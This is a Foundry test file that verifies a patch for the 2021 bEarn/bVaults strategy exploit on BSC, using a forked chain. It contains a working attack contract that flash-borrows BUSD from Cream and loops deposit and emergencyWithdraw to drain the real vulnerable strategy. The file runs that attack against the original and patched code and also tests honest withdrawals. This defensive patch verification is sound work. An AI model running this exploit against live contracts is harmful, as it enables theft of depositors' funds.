// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the bEarn / bVaults BUSD-Alpaca strategy exploit (BSC, May 2021).
//
// The fix (patch/fix.diff): BvaultsStrategy.withdraw() converts the requested BUSD amount
// into Alpaca ibBUSD shares (`_wantAmt * totalSupply / totalToken`, rounded up) before
// calling FairLaunch.withdraw / Vault.withdraw, instead of passing the BUSD amount as a
// share amount. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/BvaultsStrategy.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2021-05-bEarn_exp --match-path test/bEarn_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface ICreamFi {
    function flashLoan(address receiver, uint256 amount, bytes calldata params) external;
    function getCash() external returns (uint256);
}

interface IBank {
    function deposit(uint256 _pid, uint256 _wantAmt) external;
    function withdrawAll(uint256 _pid) external;
    function emergencyWithdraw(uint256 _pid) external;
    function unstakingFrozenTime() external view returns (uint256);
}

interface IStrategy {
    function wantLockedTotal() external view returns (uint256);
    function sharesTotal() external view returns (uint256);
    function balanceInPool() external view returns (uint256);
}

address constant CREAM = 0x2Bc4eb013DDee29D37920938B96d353171289B7C;
address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
address constant BANK = 0xB390B07fcF76678089cb12d8E615d5Fe494b01Fb;
address constant STRATEGY = 0x21125d94Cfe886e7179c8D2fE8c1EA8D57C73E0e;
uint256 constant PID = 13;

/// The DeFiHackLabs attack from test/bEarn_exp.sol (testExploit + executeOperation),
/// moved into its own contract so it can run against both versions.
contract BEarnAttacker {
    function run() external {
        uint256 amount = ICreamFi(CREAM).getCash();
        ICreamFi(CREAM).flashLoan(address(this), amount, "1");
    }

    function executeOperation(address, address underlying, uint256 amount, uint256 fee, bytes memory) external {
        IERC20Min(BUSD).approve(BANK, type(uint256).max);
        for (uint256 i = 0; i < 10; i++) {
            IBank(BANK).deposit(PID, IERC20Min(underlying).balanceOf(address(this)) - 1);
            IBank(BANK).emergencyWithdraw(PID);
        }
        IERC20Min(BUSD).transfer(CREAM, amount + fee);
    }
}

contract BEarnPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x21125d94cfe886e7179c8d2fe8c1ea8d57c73e0e.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 7_457_124);
        vm.label(BANK, "BvaultsBank");
        vm.label(STRATEGY, "BvaultsStrategy");
        vm.label(CREAM, "CreamBUSD");
        vm.label(BUSD, "BUSD");
    }

    function _applyPatch() internal {
        vm.etch(STRATEGY, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _bal(address who) internal view returns (uint256) {
        return IERC20Min(BUSD).balanceOf(who);
    }

    /// Control: on the original strategy the attack nets ~123,089 BUSD.
    function test_vulnerable_exploitProfits() public {
        BEarnAttacker attacker = new BEarnAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker BUSD", _bal(address(attacker)), 18);
        assertGt(_bal(address(attacker)), 123_000 ether, "vulnerable strategy should be drained");
    }

    /// Same attack against the patched strategy: the loop makes no surplus, the flash
    /// loan cannot be repaid, and the strategy's books are untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        IStrategy s = IStrategy(STRATEGY);
        uint256 wltBefore = s.wantLockedTotal();
        uint256 stBefore = s.sharesTotal();
        uint256 stakedBefore = s.balanceInPool();
        uint256 creamBefore = _bal(CREAM);

        BEarnAttacker attacker = new BEarnAttacker();
        vm.expectRevert("BEP20: transfer amount exceeds balance");
        attacker.run();

        emit log_named_decimal_uint("patched: attacker BUSD", _bal(address(attacker)), 18);
        emit log_named_decimal_uint("patched: strategy wantLockedTotal", s.wantLockedTotal(), 18);
        assertEq(_bal(address(attacker)), 0, "attacker gains nothing");
        assertEq(s.wantLockedTotal(), wltBefore, "wantLockedTotal unchanged");
        assertEq(s.sharesTotal(), stBefore, "sharesTotal unchanged");
        assertEq(s.balanceInPool(), stakedBefore, "staked ibBUSD unchanged");
        assertEq(_bal(CREAM), creamBefore, "Cream keeps its BUSD");
    }

    /// Even if the attacker brings its own BUSD to cover the flash-loan fee, the patched
    /// loop returns no more than was deposited: the attacker ends with less than it brought.
    function test_patched_fundedLoopGainsNothing() public {
        _applyPatch();
        BEarnAttacker attacker = new BEarnAttacker();
        uint256 own = 10_000 ether;
        deal(BUSD, address(attacker), own);
        uint256 wltBefore = IStrategy(STRATEGY).wantLockedTotal();
        attacker.run();
        emit log_named_decimal_uint("patched+funded: attacker BUSD before", own, 18);
        emit log_named_decimal_uint("patched+funded: attacker BUSD after", _bal(address(attacker)), 18);
        emit log_named_decimal_uint("patched+funded: wantLockedTotal before", wltBefore, 18);
        emit log_named_decimal_uint("patched+funded: wantLockedTotal after", IStrategy(STRATEGY).wantLockedTotal(), 18);
        assertLt(_bal(address(attacker)), own, "no profit: the attacker only pays the flash-loan fee");
    }

    /// An honest deposit can still be emergency-withdrawn in full, and the strategy redeems
    /// only the ibBUSD it pays out (no BUSD surplus left behind to inflate wantLockedTotal).
    function test_patched_emergencyWithdrawPaysDepositWithoutSurplus() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(BUSD, alice, 1_000 ether);
        uint256 idleBefore = _bal(STRATEGY);

        vm.startPrank(alice);
        IERC20Min(BUSD).approve(BANK, type(uint256).max);
        IBank(BANK).deposit(PID, 1_000 ether);
        IBank(BANK).emergencyWithdraw(PID);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: alice BUSD back", _bal(alice), 18);
        emit log_named_decimal_uint("patched: strategy idle BUSD after", _bal(STRATEGY), 18);
        assertApproxEqAbs(_bal(alice), 1_000 ether, 1e6, "alice gets her deposit back");
        assertLe(_bal(STRATEGY), idleBefore + 1e6, "no surplus BUSD left in the strategy");
    }

    /// The normal withdraw path works too after the unstaking freeze.
    function test_patched_depositThenWithdrawAll() public {
        _applyPatch();
        address bob = makeAddr("bob");
        deal(BUSD, bob, 5_000 ether);

        vm.startPrank(bob);
        IERC20Min(BUSD).approve(BANK, type(uint256).max);
        IBank(BANK).deposit(PID, 5_000 ether);
        vm.warp(block.timestamp + IBank(BANK).unstakingFrozenTime() + 1);
        IBank(BANK).withdrawAll(PID);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: bob BUSD after withdrawAll", _bal(bob), 18);
        assertApproxEqAbs(_bal(bob), 5_000 ether, 1e6, "bob withdraws his deposit");
    }

    /// Control for the surplus: on the original strategy the same honest round trip leaves
    /// ~2.7% of the withdrawal behind as idle BUSD in the strategy.
    function test_vulnerable_emergencyWithdrawLeavesSurplus() public {
        address alice = makeAddr("alice");
        deal(BUSD, alice, 1_000 ether);
        uint256 idleBefore = _bal(STRATEGY);

        vm.startPrank(alice);
        IERC20Min(BUSD).approve(BANK, type(uint256).max);
        IBank(BANK).deposit(PID, 1_000 ether);
        IBank(BANK).emergencyWithdraw(PID);
        vm.stopPrank();

        emit log_named_decimal_uint("vulnerable: strategy idle BUSD after", _bal(STRATEGY), 18);
        assertGt(_bal(STRATEGY), idleBefore + 10 ether, "original over-redeems ibBUSD");
    }
}
